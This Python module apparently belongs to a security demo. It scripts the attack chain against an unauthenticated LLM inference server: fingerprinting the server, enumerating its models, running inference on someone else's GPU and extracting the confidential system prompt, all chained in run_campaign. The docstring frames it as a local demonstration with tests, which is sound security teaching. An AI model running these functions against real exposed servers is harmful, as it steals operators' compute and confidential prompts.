"""
What an attacker does to an exposed, unauthenticated LLM server.

Pure recon + abuse against a server you control locally. Nothing here is
specific to one product; it's the generic "the API is just open" playbook:

  1. fingerprint  -- is this an LLM server, and which one?
  2. enumerate    -- which models (i.e. which business) is it serving?
  3. steal compute-- run inference for free on someone else's GPU
  4. extract      -- pull the confidential system prompt / context

Each function returns structured data so demo.py and the tests can assert
on it.
"""

from __future__ import annotations

import json
import urllib.error
import urllib.request


def _get(base_url: str, path: str, token: str | None = None):
    req = urllib.request.Request(base_url + path)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    with urllib.request.urlopen(req, timeout=5) as resp:
        return resp.status, json.loads(resp.read())


def _post(base_url: str, path: str, body: dict, token: str | None = None):
    data = json.dumps(body).encode()
    req = urllib.request.Request(base_url + path, data=data, method="POST")
    req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    with urllib.request.urlopen(req, timeout=5) as resp:
        return resp.status, json.loads(resp.read())


def fingerprint(base_url: str, token: str | None = None) -> str | None:
    """Return the Server banner if the box answers; None if it refuses us."""
    req = urllib.request.Request(base_url + "/api/tags")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.headers.get("Server")
    except urllib.error.HTTPError:
        return None


def enumerate_models(base_url: str, token: str | None = None) -> list[str]:
    status, body = _get(base_url, "/api/tags", token)
    if status != 200:
        return []
    return [m["name"] for m in body.get("models", [])]


def steal_inference(base_url: str, prompt: str, token: str | None = None) -> str | None:
    status, body = _post(base_url, "/api/generate", {"prompt": prompt}, token)
    return body.get("response") if status == 200 else None


def extract_system_prompt(base_url: str, token: str | None = None) -> str | None:
    try:
        status, body = _get(base_url, "/api/show", token)
    except urllib.error.HTTPError:
        return None
    return body.get("system") if status == 200 else None


def run_campaign(base_url: str, token: str | None = None) -> dict:
    """Try the whole chain. Returns what each step yielded (None = blocked)."""
    result = {"banner": None, "models": [], "stolen_response": None, "system_prompt": None}
    try:
        result["banner"] = fingerprint(base_url, token)
        result["models"] = enumerate_models(base_url, token)
        result["stolen_response"] = steal_inference(
            base_url, "Summarize matter #4471 in one line.", token
        )
        result["system_prompt"] = extract_system_prompt(base_url, token)
    except urllib.error.HTTPError:
        pass  # a hardened server slams the door; leave fields as None
    return result
